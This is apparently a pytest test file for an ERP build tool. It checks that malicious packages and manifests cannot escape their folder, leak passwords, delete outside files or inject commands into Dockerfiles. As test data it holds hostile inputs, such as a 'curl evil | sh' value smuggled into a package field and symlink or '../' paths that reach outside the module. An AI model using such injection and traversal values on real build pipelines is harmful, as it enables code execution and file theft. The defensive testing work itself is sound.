"""What a package or a manifest can't do to the machine that builds (issue #621)."""

from __future__ import annotations

import hashlib
import io
import json
import shutil
import subprocess
import sys
import tarfile
import zipfile
from collections.abc import Callable
from pathlib import Path

import pytest
from erp_cli import build as build_module
from erp_cli.build import BuildError, ModuleSource, run_build
from erp_cli.cli import app
from erp_core.modules.manifest import load_manifest
from test_build import write_manifest, write_module
from test_module_packages import ROOT, _serve
from typer.testing import CliRunner

PASSWORD = "s3cret-pw"


def _package(folder: Path, version: str = "0.1.0", *extra: tarfile.TarInfo, **values: str) -> Path:
    """A source package of a small module, with ``extra`` members."""
    folder.mkdir(exist_ok=True)
    module_dir = write_module(folder / version, "shop", **values)  # type: ignore[arg-type]
    manifest = module_dir / "module.yaml"
    manifest.write_text(manifest.read_text().replace("0.1.0", version))
    artifact = folder / f"shop-{version}.tar.gz"
    with tarfile.open(artifact, "w:gz") as archive:
        archive.add(module_dir, f"shop-{version}")
        for member in extra:
            archive.addfile(member, io.BytesIO(b"x" * member.size))
    return artifact


def _member(name: str, link: str = "", *, hard: bool = False) -> tarfile.TarInfo:
    member = tarfile.TarInfo(name)
    if link:
        member.type, member.linkname = (tarfile.LNKTYPE if hard else tarfile.SYMTYPE), link
    else:
        member.size = 3
    return member


def _build(
    base: Path, version: str = "0.1.0", *, frozen: bool = False, name: str = "shop"
) -> dict[str, Path]:
    """Build in ``base``; the cache is the one of all builds of the test."""
    base.mkdir(exist_ok=True)
    source = {"package": f"shop=={version}"}
    return run_build(
        manifest=write_manifest(base / "justerp.deploy.yaml", [{"name": name, "source": source}]),
        out=base / "build",
        lock_path=None,
        frozen=frozen,
        push=False,
        repo_root=ROOT,
        cache_dir=base.parent / "cache",
    )


def _staged(written: dict[str, Path]) -> list[Path]:
    return list((written["compose"].parent / "staging" / "artifacts").iterdir())


# -- the file belongs to its hash --------------------------------------------
def test_the_staged_file_is_the_one_of_the_lockfile(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Two distributions share the cache, and one goes back to the older version."""
    old, new = _package(tmp_path, "0.1.0"), _package(tmp_path, "0.2.0")
    downloads = _serve(monkeypatch, old)
    _build(tmp_path / "a", "0.1.0")
    _serve(monkeypatch, new)
    [staged] = _staged(_build(tmp_path / "b", "0.2.0"))
    assert staged.read_bytes() == new.read_bytes()

    [staged] = _staged(_build(tmp_path / "a", "0.1.0", frozen=True))
    assert (staged.name, staged.read_bytes()) == (old.name, old.read_bytes())
    assert len(downloads) == 1


@pytest.mark.parametrize("damage", [Path.unlink, lambda path: path.write_bytes(b"other")])
def test_a_missing_or_changed_file_is_downloaded_again(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, damage: Callable[[Path], object]
) -> None:
    artifact = _package(tmp_path)
    downloads = _serve(monkeypatch, artifact)
    _build(tmp_path / "a")
    [kept] = (tmp_path / "cache").glob("*.package")
    damage(kept)
    [staged] = _staged(_build(tmp_path / "a", frozen=True))
    assert staged.read_bytes() == artifact.read_bytes()
    assert len(downloads) == 2


def test_a_file_with_another_hash_is_not_staged(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _serve(monkeypatch, _package(tmp_path))
    check_metadata = build_module.check_metadata

    def replaced_meanwhile(fetched: dict[str, build_module.FetchedModule]) -> None:
        build_module._package_file(fetched["shop"].source_dir).write_bytes(b"other")
        check_metadata(fetched)

    monkeypatch.setattr(build_module, "check_metadata", replaced_meanwhile)
    with pytest.raises(BuildError, match=r"is not the package shop-0\.1\.0\.tar\.gz of the lock"):
        _build(tmp_path / "a")
    assert not (tmp_path / "a" / "build" / "Dockerfile.backend").exists()


# -- passwords ---------------------------------------------------------------
@pytest.mark.parametrize(
    "address",
    [
        f"https://user:{PASSWORD}@pypi.example/simple",
        f"https://{PASSWORD}@pypi.example/simple",
        f"https://user:{PASSWORD}@@pypi.example/simple",
        f"https://user:a/{PASSWORD}@pypi.example/simple",
        f"git+https://user:{PASSWORD}@pypi.example/simple",
    ],
)
def test_a_message_has_no_password_of_an_address(address: str) -> None:
    said = str(BuildError(f"Command 'pip --index-url {address}' failed: cannot reach '{address}'"))
    assert PASSWORD not in said
    assert said.count("***@pypi.example/simple'") == 2


def test_an_address_without_a_password_stays() -> None:
    said = "cannot clone https://git.example:8443/shop.git or git@git.example:shop.git"
    assert str(BuildError(said)) == said


def test_what_a_program_prints_is_passed_on_without_passwords() -> None:
    printed = f"import sys; sys.exit('no such page: https://user:{PASSWORD}@pypi.example/x')"
    with pytest.raises(BuildError, match=r"no such page: https://\*\*\*@pypi\.example/x") as failed:
        build_module._run([sys.executable, "-c", printed])
    assert PASSWORD not in str(failed.value)
    assert failed.value.__cause__ is None


@pytest.mark.skipif(shutil.which("git") is None, reason="git executable not on PATH")
@pytest.mark.parametrize("schema_applies", [True, False])
def test_erp_build_shows_no_password_of_a_git_address(tmp_path: Path, schema_applies: bool) -> None:
    source = {"git": f"http://user:{PASSWORD}@127.0.0.1:9/shop.git", "ref": "v1"}
    if schema_applies:  # Its message quotes what it refuses.
        source["surprise"] = "x"
        shutil.copytree(ROOT / "schemas", tmp_path / "schemas")
    manifest = write_manifest(
        tmp_path / "justerp.deploy.yaml", [{"name": "shop", "source": source}]
    )
    options = ["--cache-dir", str(tmp_path / "cache"), "--repo-root", str(ROOT)]
    done = CliRunner().invoke(app, ["build", "--manifest", str(manifest), *options])
    assert done.exit_code == 1, done.output
    assert "error: " in done.output
    assert PASSWORD not in done.output


# -- links and names in a package --------------------------------------------
@pytest.mark.parametrize(
    "member",
    [
        _member("shop-0.1.0/metadata/x.txt", "/etc/hosts"),
        _member("shop-0.1.0/x.txt", "../../../secret.txt"),
        _member("shop-0.1.0/x.txt", "../../../secret.txt", hard=True),
        # In the archive still, but out of the module.
        _member("shop-0.1.0/x.txt", "../secret.txt"),
        _member("../../escaped.txt"),
        _member("shop-0.1.0/loop", "loop"),
    ],
    ids=["absolute", "relative", "hard", "beside", "name", "to itself"],
)
def test_a_package_cannot_reach_out_of_its_folder(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, member: tarfile.TarInfo
) -> None:
    (tmp_path / "secret.txt").write_text(PASSWORD)
    _serve(monkeypatch, _package(tmp_path, "0.1.0", member))
    with pytest.raises(BuildError, match=r"cannot extract artifact|leads out of the module"):
        _build(tmp_path / "a")
    assert not list(tmp_path.rglob("escaped.txt"))
    assert not (tmp_path / "a" / "build").exists()


def test_a_link_inside_a_package_works(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _serve(monkeypatch, _package(tmp_path, "0.1.0", _member("shop-0.1.0/same", "module.yaml")))
    staging = _build(tmp_path / "a")["compose"].parent / "staging" / "modules" / "shop"
    assert (staging / "same").read_text() == (staging / "module.yaml").read_text()


def test_a_zip_is_unpacked_too(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    module_dir = write_module(tmp_path, "shop")
    artifact = tmp_path / "shop-0.1.0.zip"
    with zipfile.ZipFile(artifact, "w") as archive:
        archive.write(module_dir / "module.yaml", "shop-0.1.0/module.yaml")
        archive.writestr("../../escaped.txt", "x")
    _serve(monkeypatch, artifact)
    [staged] = _staged(_build(tmp_path / "a"))
    assert staged.name == artifact.name
    assert not list(tmp_path.rglob("escaped.txt"))


def _build_from_git(tmp_path: Path, origin: Path) -> dict[str, Path]:
    me = ["-c", "user.email=t@t", "-c", "user.name=t"]
    for args in (["init", "-b", "main"], ["add", "-A"], [*me, "commit", "-m", "init"]):
        subprocess.run(["git", *args], cwd=origin, check=True, capture_output=True)
    source: dict[str, object] = {"name": "shop"}
    source["source"] = {"git": str(origin), "ref": "main"}
    return run_build(
        manifest=write_manifest(tmp_path / "justerp.deploy.yaml", [source]),
        out=tmp_path / "build",
        lock_path=None,
        frozen=False,
        push=False,
        repo_root=ROOT,
        cache_dir=tmp_path / "cache",
    )


@pytest.mark.skipif(shutil.which("git") is None, reason="git executable not on PATH")
def test_a_link_out_of_a_git_module_is_refused(tmp_path: Path) -> None:
    origin = write_module(tmp_path, "shop")
    (origin / "x.txt").symlink_to("/etc/hosts")
    with pytest.raises(BuildError, match=r"x\.txt is a link that leads out of the module"):
        _build_from_git(tmp_path, origin)


@pytest.mark.skipif(shutil.which("git") is None, reason="git executable not on PATH")
def test_the_address_of_a_git_module_reaches_no_image(tmp_path: Path) -> None:
    """`.git/config` holds it, with its password."""
    staging = _build_from_git(tmp_path, write_module(tmp_path, "shop"))["compose"].parent
    assert (staging / "staging/modules/shop/module.yaml").is_file()
    assert not list(staging.rglob(".git"))
    assert {"**/.git", "**/.env", "**/.env.*"} <= set((ROOT / ".dockerignore").read_text().split())


# -- values that reach a Dockerfile ------------------------------------------
@pytest.mark.parametrize(
    ("version", "frontend", "npm_name", "message"),
    [
        ("0.1.0", "x; curl evil | sh #", None, "invalid frontend_package 'x; curl evil"),
        ("0.1.0", "--global", None, "invalid frontend_package '--global'"),
        # A version may have blanks around it, for Python.
        ("'0.1.0\\n'", "@acme/shop", None, "Module 'shop': invalid version"),
        ("0.1.0", "@acme/shop", "x\nRUN evil", "invalid name in frontend/package.json"),
    ],
)
def test_a_value_that_is_no_name_reaches_no_dockerfile(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    *,
    version: str,
    frontend: str | None,
    npm_name: str | None,
    message: str,
) -> None:
    module_dir = write_module(tmp_path, "shop", frontend_package=frontend)
    manifest = module_dir / "module.yaml"
    manifest.write_text(manifest.read_text().replace("0.1.0", version.replace("'", '"')))
    if npm_name:
        (module_dir / "frontend").mkdir()
        (module_dir / "frontend" / "package.json").write_text(json.dumps({"name": npm_name}))
    artifact = tmp_path / "shop-0.1.0.tar.gz"
    with tarfile.open(artifact, "w:gz") as archive:
        archive.add(module_dir, "shop-0.1.0")
    _serve(monkeypatch, artifact)
    with pytest.raises(BuildError, match=message.replace("|", r"\|")):
        _build(tmp_path / "a")
    assert not list(tmp_path.rglob("Dockerfile.*"))


def test_a_file_name_that_is_none_reaches_no_dockerfile(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    artifact = _package(tmp_path).rename(tmp_path / "shop\nRUN evil.tar.gz")
    _serve(monkeypatch, artifact)
    with pytest.raises(BuildError, match="invalid file name of its package"):
        _build(tmp_path / "a")
    assert not list(tmp_path.rglob("Dockerfile.*"))


def test_a_python_package_may_have_a_dotted_name(tmp_path: Path) -> None:
    manifest = load_manifest(
        write_module(tmp_path, "shop", python_package="acme.shop") / "module.yaml"
    )
    code = tmp_path / "shop" / "src" / "acme" / "shop"
    code.mkdir(parents=True)
    with pytest.raises(BuildError, match=r"has no Python package 'acme\.shop'"):
        build_module._check_has_code(manifest, tmp_path / "shop", artifact="shop.zip")
    (code / "__init__.py").write_text("")
    build_module._check_has_code(manifest, tmp_path / "shop", artifact="shop.zip")


def test_ordinary_values_are_taken(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _serve(monkeypatch, _package(tmp_path, "0.2.0-rc.1", frontend_package="@acme/shop.web_2"))
    web = _build(tmp_path / "a")["web_dockerfile"].read_text()
    assert " add @acme/shop.web_2@0.2.0-rc.1 " in web


# -- nothing outside the cache is removed ------------------------------------
@pytest.mark.parametrize("name", ["../../victim", "/victim", "..", "a/b", "Shop", "shop\n", ""])
def test_a_module_name_that_is_none_is_refused(name: str) -> None:
    with pytest.raises(BuildError, match="invalid module name"):
        ModuleSource(name=name, kind="builtin")


def _tree(folder: Path) -> dict[str, str]:
    return {
        str(path.relative_to(folder)): hashlib.sha256(path.read_bytes()).hexdigest()
        for path in folder.rglob("*")
        if path.is_file()
    }


@pytest.mark.parametrize("suffix", ["", "-download", "-unpacked"])
def test_no_folder_outside_the_cache_is_removed(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, suffix: str
) -> None:
    """The manifest is outside of a checkout, so no schema looks at the name."""
    victim = tmp_path / f"victim{suffix}"
    victim.mkdir()
    (victim / "mine.txt").write_text("mine")
    downloads = _serve(monkeypatch, _package(tmp_path / "packed"))
    before = _tree(victim)
    with pytest.raises(BuildError, match=r"invalid module name '\.\./victim'"):
        _build(tmp_path / "a", name="../victim")
    assert _tree(victim) == before
    assert downloads == []


def test_only_what_is_inside_can_be_removed(tmp_path: Path) -> None:
    cache, victim = tmp_path / "cache", tmp_path / "victim"
    (cache / "old").mkdir(parents=True)
    victim.mkdir()
    (cache / "link").symlink_to(victim)
    for path in (cache / ".." / "victim", cache / "link", cache, tmp_path):
        with pytest.raises(BuildError, match="Refused to remove it"):
            build_module._remove_tree(path, inside=cache, what="it")
    assert victim.is_dir()
    build_module._remove_tree(cache / "old", inside=cache, what="it")
    assert not (cache / "old").exists()


# -- what gets into a package ------------------------------------------------
def test_secrets_beside_the_code_are_not_packed(tmp_path: Path) -> None:
    """Hatch leaves out what the .gitignore of the repository names."""
    (tmp_path / ".git").mkdir()
    shutil.copy2(ROOT / ".gitignore", tmp_path)
    module_dir = tmp_path / "modules" / "crm"
    module_dir.mkdir(parents=True)
    for name in ("pyproject.toml", "module.yaml", "src/erp_crm/__init__.py"):
        (module_dir / name).parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(ROOT / "modules" / "crm" / name, module_dir / name)
    for name in (".env", ".env.production", ".env.example", "src/erp_crm/key.pem"):
        (module_dir / name).write_text(PASSWORD)
    command = ["uv", "build", "--quiet", "--sdist", "--out-dir", str(tmp_path), str(module_dir)]
    done = subprocess.run(command, capture_output=True, text=True, check=False)
    assert done.returncode == 0, done.stderr
    [sdist] = tmp_path.glob("*.tar.gz")
    with tarfile.open(sdist) as archive:
        packed = {name.partition("/")[2] for name in archive.getnames()}
    assert {"module.yaml", "src/erp_crm/__init__.py", ".env.example"} <= packed
    assert not packed & {".env", ".env.production", "src/erp_crm/key.pem"}
